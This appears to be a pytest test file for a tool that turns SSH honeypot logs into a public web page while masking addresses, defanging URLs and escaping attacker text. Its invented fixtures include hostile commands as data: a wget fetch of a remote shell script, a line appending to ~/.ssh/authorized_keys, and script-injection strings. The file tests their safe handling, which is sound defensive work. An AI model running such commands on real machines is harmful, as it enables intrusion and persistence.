"""The page builder and its safety check, on invented logs with documentation addresses."""
import datetime as dt
import gzip
import json
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parents[1] / "report"))
import analyse  # noqa: E402
import check  # noqa: E402
import page  # noqa: E402

DAY = dt.date(2026, 1, 30)
CONFIG = {"window_days": 30, "mask_ips": True, "live": False, "contact": "", "site": "delear.dev"}
PLACES = {"192.0.2.10": ("NL", 52, 5), "192.0.2.11": ("NL", 52, 5), "198.51.100.20": ("JP", 36, 140)}


def session(sid, ip, day=DAY, user="root", password="hunter2222", commands=(), forwards=0, banner="SSH-2.0-Go"):
    def e(kind, **extra):
        return {"eventid": f"cowrie.{kind}", "session": sid, "src_ip": ip, "protocol": "ssh",
                "timestamp": f"{day}T10:00:00.000000Z", **extra}
    return ([e("session.connect"), e("client.version", version=banner),
             e("login.success", username=user, password=password)]
            + [e("command.input", input=c) for c in commands]
            + [e("direct-tcpip.request", dst_ip="203.0.113.99", dst_port=25) for _ in range(forwards)])


@pytest.fixture
def result(tmp_path):
    events = {
        DAY: session("a", "192.0.2.10", commands=["uname -a"])
        + session("b", "192.0.2.11", commands=["cat /proc/cpuinfo", "echo x >> ~/.ssh/authorized_keys"])
        + session("c", "198.51.100.20", forwards=3, banner="<script>alert(1)</script>")
        + session("d", "198.51.100.20", user="john.smith", password="{{data}}"),
        DAY - dt.timedelta(days=2): session("e", "192.0.2.10", DAY - dt.timedelta(days=2)),
        DAY - dt.timedelta(days=30): session("old", "192.0.2.77", DAY - dt.timedelta(days=30)),
    }
    for day, items in events.items():
        with gzip.open(tmp_path / f"cowrie-{day}.json.gz", "wt") as f:
            f.writelines(json.dumps(e) + "\n" for e in items)
    (tmp_path / "manifest.json").write_text(json.dumps({"never_publish": ["203.0.113.5", "vps-host"]}))
    return analyse.read(tmp_path, DAY, 30)


def verdict(r, findings=None, **config):
    config = {**CONFIG, **config}
    html = page.render(r, PLACES, config, findings)
    empty = page.render(analyse.Result(DAY, 30), {}, config)
    return html, check.problems(html, empty, r, config["mask_ips"])


def test_counts(result):
    v = page.View(result, PLACES, True)
    assert v.count == 5 and len(result.present) == 2
    assert v.totals == [1, 1, 1, 2]
    assert v.sum_forwards == 3
    assert v.sources["192.0.2.x"]["sessions"] == 3 and len(v.sources["192.0.2.x"]["ips"]) == 2
    data = page.map_data(v)
    assert data == {"JP": [2, 1, 36, 140], "NL": [3, 2, 52, 5]}


def test_masked_page_is_clean(result):
    html, found = verdict(result)
    assert found == []
    assert "192.0.2.x" in html and "192.0.2.10" not in html
    for private in ("john.smith", "alert(1)"):
        assert private not in html
    assert "Unusual banner" in html and "28 Jan" in html


def test_full_addresses_are_one_switch(result):
    html, found = verdict(result, mask_ips=False)
    assert found == [] and "192.0.2.10" in html


@pytest.mark.parametrize("text, problem", [
    ("Seen from 192.0.2.10 today.", "source address"),
    ("The server 203.0.113.5 was hit.", "honeypot server"),
    ("The server (vps-host) was hit.", "honeypot server"),
    ("The server 5-113-0-203 was hit.", "honeypot server"),
])
def test_leaks_are_refused(result, text, problem):
    _, found = verdict(result, [("Finding.", text)])
    assert any(problem in f for f in found)


def test_attacker_text_is_shown_but_harmless(tmp_path):
    commands = ["wget http://198.51.100.99/x.sh", "ssh root@203.0.113.5", "echo 192.0.2.10 192.0.2.100",
                "<img src=x onerror=alert(1)>", "mail someone@example.com", "echo a\u202eb",
                "ping 203-0-113-5", "ping 5.113.0.203", "ping 3405803781", "ping cb007105", "ping vps-host"]
    events = [e for n, ip in enumerate(["192.0.2.10", "192.0.2.11"])
              for e in session(f"s{n}", ip, password="203.0.113.5", commands=commands, forwards=1)]
    with gzip.open(tmp_path / f"cowrie-{DAY}.json.gz", "wt") as f:
        f.writelines(json.dumps(e) + "\n" for e in events)
    (tmp_path / "manifest.json").write_text(json.dumps({"never_publish": ["203.0.113.5", "vps-host"]}))
    html, found = verdict(analyse.read(tmp_path, DAY, 30))
    assert found == []
    assert "wget hxxp://198.51.100.99/x.sh" in html and "echo 192.0.2.x 192.0.2.100" in html
    assert "&lt;img src=x onerror=alert(1)&gt;" in html and "[e-mail]" in html
    assert "\u202e" not in html and "someone@example.com" not in html
    assert html.count("ping [server]") == 5 and "203.0.113.99" in html


def test_foreign_code_is_refused(result):
    html, _ = verdict(result)
    empty = page.render(analyse.Result(DAY, 30), {}, CONFIG)
    for bad in ("<script>x()</script>", '<b onclick="x()">hi</b>'):
        assert check.problems(html.replace("</main>", bad + "</main>"), empty, result, True)


def test_rare_passwords_stay_private(result):
    html, _ = verdict(result)
    assert "hunter2222" in html and "{{data}}" not in html


def test_repeats_of_a_command_are_one_row():
    a, b = ("rm -f /bin/c5xrdvm89vndkxnilwo1xuaipk", "rm -f /bin/0qfzk2wlzq8zb1p8mn0uy0opii")
    assert analyse.same_command(a) == analyse.same_command(b) == "rm -f /bin/<random>"
    assert analyse.same_command("cat /proc/cpuinfo") == "cat /proc/cpuinfo"


def test_findings_are_escaped(result):
    html, found = verdict(result, [("<script>x()</script>", "{{data}}")])
    assert "<script>x()" not in html and html.count('id="data"') == 1


def test_filter_data_adds_up(result):
    v = page.View(result, PLACES, True)
    days = page.day_data(v)
    assert len(days) == 30 and [d[1] for d in days].count("none") == 28
    assert sum(sum(d[2]) for d in days) == v.count
    behaviours = page.behaviour_data(v)
    assert {t: sum(c for c, _ in d.values()) for t, d in behaviours.items()} == {
        t: v.tags[t][0] for t in v.tags if t not in page.HIDDEN_CARDS}


def test_long_text_is_folded_not_cut():
    assert page.fold("x", "short") == "x"
    assert page.fold("<code>long</code>", "a" * 300) == '<div class="fold"><code>long</code></div>'


def test_echo_is_a_quick_check():
    assert analyse.QUICK_CHECK.fullmatch("echo word") and not analyse.QUICK_CHECK.fullmatch("echo x > file")


def test_server_address_is_refused_even_with_full_addresses(result):
    result.ips.add("203.0.113.5")
    _, found = verdict(result, [("Finding.", "203.0.113.5")], mask_ips=False)
    assert found


def test_about_page_is_built_and_linked(result):
    config = json.loads((page.HERE / "config.json").read_text())
    about = page.render_about(config)
    assert (page.HERE.parent / "docs" / "about.html").read_text() == about, "rebuild docs/about.html"
    assert "{{" not in about and check.problems(about, about, result, True) == []
    assert 'href="about.html"' in verdict(result)[0] and 'href="./"' in about


def test_visits_are_counted_only_when_set(result):
    off, _ = verdict(result)
    assert "goatcounter" not in off and "connect-src" not in off and "sendBeacon" not in off
    on, found = verdict(result, stats="example")
    about = page.render_about({**CONFIG, "stats": "example"})
    assert found == [] and 'id="visitors"' in on
    for html in (on, about):
        assert "connect-src https://example.goatcounter.com/count; base-uri" in html
        assert "sendBeacon(`https://example.goatcounter.com/count?${visit}`)" in html
        assert 'location.hostname === "delear.dev"' in html and "{{" not in html
    with pytest.raises(ValueError):
        verdict(result, stats="evil.example/x")


def test_written_findings_say_who_wrote_them(result):
    note = "Written by Claude"
    assert note in verdict(result, [("Finding.", "Text.")])[0] and note not in verdict(result)[0]
